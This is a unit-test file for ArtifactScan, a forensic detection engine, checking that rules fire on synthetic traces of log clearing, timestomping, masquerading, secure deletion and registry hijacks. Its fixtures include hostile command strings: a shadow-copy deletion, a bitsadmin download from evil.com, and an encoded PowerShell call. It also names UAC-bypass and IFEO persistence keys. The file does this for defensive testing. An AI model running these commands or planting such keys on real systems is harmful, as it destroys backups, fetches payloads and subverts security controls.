"""
tests/test_rules.py
Unit tests for ArtifactScan static detection rules.
Run with: python -m pytest tests/ -v

Tests verify:
  - Each rule fires on synthetic positive data
  - Each rule does NOT fire on clean negative data
  - Rules are independent (one rule failure doesn't affect others)
  - Pipeline never crashes on empty or malformed DataFrames
"""

import sys
import os
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

import pytest
import pandas as pd
import numpy as np
from engine.rules_static import run_static_rules, STATIC_RULES
from engine.normalizer import normalize


def _base_df(**kwargs):
    """Create minimal valid DataFrame for testing."""
    row = {
        "filename":     "test.exe",
        "path":         "c:/windows/system32/test.exe",
        "size":         1024,
        "created":      pd.Timestamp("2024-01-01", tz="UTC"),
        "modified":     pd.Timestamp("2024-01-01", tz="UTC"),
        "accessed":     pd.Timestamp("2024-01-02", tz="UTC"),
        "si_created":   pd.Timestamp("2024-01-01", tz="UTC"),
        "si_modified":  pd.Timestamp("2024-01-01", tz="UTC"),
        "si_accessed":  pd.Timestamp("2024-01-02", tz="UTC"),
        "fn_created":   pd.Timestamp("2024-01-01", tz="UTC"),
        "fn_modified":  pd.Timestamp("2024-01-01", tz="UTC"),
        "is_deleted":   False,
        "is_dir":       False,
        "inode":        1000,
        "source":       "mft",
        "rule_flags":   [],
        "anomaly_score": 0.0,
        "classification": "",
        "description":  "",
    }
    row.update(kwargs)
    return pd.DataFrame([row])


class TestTimestampRules:
    def test_T1_fires_on_si_fn_mismatch(self):
        df = _base_df(
            si_modified=pd.Timestamp("2020-01-01", tz="UTC"),
            fn_modified=pd.Timestamp("2024-01-01", tz="UTC"),
        )
        df = run_static_rules(df)
        assert any("T1" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_T1_no_fire_on_clean(self):
        df = _base_df()
        df = run_static_rules(df)
        assert not any("T1" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_T2_fires_created_after_modified(self):
        df = _base_df(
            si_created=pd.Timestamp("2024-06-01", tz="UTC"),
            si_modified=pd.Timestamp("2024-01-01", tz="UTC"),
        )
        df = run_static_rules(df)
        assert any("T2" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_T3_impossible_year(self):
        df = _base_df(si_modified=pd.Timestamp("1995-01-01", tz="UTC"))
        df = run_static_rules(df)
        assert any("T3:impossible_year" in str(f) for f in df.iloc[0]["rule_flags"])


class TestLogRules:
    def test_L1_fires_on_zero_evtx(self):
        df = _base_df(filename="Security.evtx", size=0)
        df = run_static_rules(df)
        assert any("L1" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_L1_fires_on_event_1102(self):
        df = _base_df(filename="1102", description="audit log was cleared")
        df = run_static_rules(df)
        assert any("L1" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_L2_fires_on_zero_syslog(self):
        df = _base_df(filename="syslog", path="/var/log/syslog", size=0)
        df = run_static_rules(df)
        assert any("L2" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_L2_fires_on_empty_bash_history(self):
        df = _base_df(filename=".bash_history", size=0)
        df = run_static_rules(df)
        assert any("L2:shell_history_wiped" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_L3_fires_on_deleted_pf(self):
        df = _base_df(filename="CMD.EXE-ABC123.pf", is_deleted=True)
        df = run_static_rules(df)
        assert any("L3" in str(f) for f in df.iloc[0]["rule_flags"])


class TestExecutionRules:
    def test_E2_fires_on_masquerade(self):
        df = _base_df(
            filename="svchost.exe",
            path="c:/users/public/svchost.exe",
            source="shimcache",
        )
        df = run_static_rules(df)
        assert any("E2" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_E2_no_fire_on_legit_path(self):
        df = _base_df(
            filename="svchost.exe",
            path="c:/windows/system32/svchost.exe",
            source="shimcache",
        )
        df = run_static_rules(df)
        assert not any("E2" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_E4_fires_on_lolbas(self):
        df = _base_df(
            filename="certutil.exe",
            path="c:/users/attacker/certutil.exe",
            source="shimcache",
        )
        df = run_static_rules(df)
        assert any("E4" in str(f) for f in df.iloc[0]["rule_flags"])


class TestSecureDeletion:
    def test_S1_fires_on_sdelete_pattern(self):
        df = _base_df(filename="ZZZZZZZ.ZZZ")
        df = run_static_rules(df)
        assert any("S1:sdelete_rename_pattern" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_S2_fires_on_ads(self):
        df = _base_df(filename="document.docx:hidden.exe")
        df = run_static_rules(df)
        assert any("S2:ads_executable_payload" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_S3_fires_on_vss_command(self):
        df = _base_df(description="vssadmin delete shadows /all /quiet")
        df = run_static_rules(df)
        assert any("S3" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_S4_fires_on_devshm_exe(self):
        df = _base_df(filename="payload.exe", path="/dev/shm/payload.exe")
        df = run_static_rules(df)
        assert any("S4:executable_in_devshm" in str(f) for f in df.iloc[0]["rule_flags"])


class TestObfuscation:
    def test_O3_fires_on_base64_ps(self):
        b64 = "A" * 60  # simulate long base64
        df = _base_df(description=f"powershell -enc {b64}")
        df = run_static_rules(df)
        assert any("O3:powershell_base64_encoded" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_B1_fires_on_bitsadmin(self):
        df = _base_df(description="bitsadmin /transfer job http://evil.com/payload.exe")
        df = run_static_rules(df)
        assert any("B1" in str(f) for f in df.iloc[0]["rule_flags"])


class TestSecurityToolRules:
    def test_X1_fires_on_sysmon_removal(self):
        df = _base_df(
            path="hklm/system/currentcontrolset/services/sysmon",
            is_deleted=True,
            source="registry",
        )
        df = run_static_rules(df)
        assert any("X1:sysmon_service_removed" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_A2_fires_on_uac_bypass_key(self):
        df = _base_df(
            path=r"software\classes\ms-settings\shell\open\command",
            source="registry",
        )
        df = run_static_rules(df)
        assert any("A2" in str(f) for f in df.iloc[0]["rule_flags"])

    def test_R1_fires_on_ifeo_hijack(self):
        df = _base_df(
            path=r"image file execution options\sethc.exe",
            source="registry",
        )
        df = run_static_rules(df)
        assert any("R1:ifeo_debugger_hijack" in str(f) for f in df.iloc[0]["rule_flags"])


class TestPipelineRobustness:
    def test_empty_dataframe_does_not_crash(self):
        df = pd.DataFrame(columns=["filename","path","size","rule_flags","source"])
        df["rule_flags"] = []
        try:
            run_static_rules(df)
        except Exception as e:
            pytest.fail(f"Pipeline crashed on empty DataFrame: {e}")

    def test_missing_columns_do_not_crash(self):
        df = pd.DataFrame([{"filename": "test.exe", "rule_flags": [], "source": "mft"}])
        try:
            run_static_rules(df)
        except Exception as e:
            pytest.fail(f"Pipeline crashed with missing columns: {e}")

    def test_all_rules_in_registry_have_functions(self):
        for name, fn in STATIC_RULES:
            assert callable(fn), f"Rule '{name}' is not callable"

    def test_normalize_handles_empty_frames(self):
        from engine.normalizer import normalize
        df = normalize([])
        assert isinstance(df, pd.DataFrame)

    def test_scorer_handles_small_dataset(self):
        from engine.scorer import score_artifacts
        df = _base_df()
        df["rule_flags"] = [[]]
        df = score_artifacts(df)
        assert "anomaly_score" in df.columns
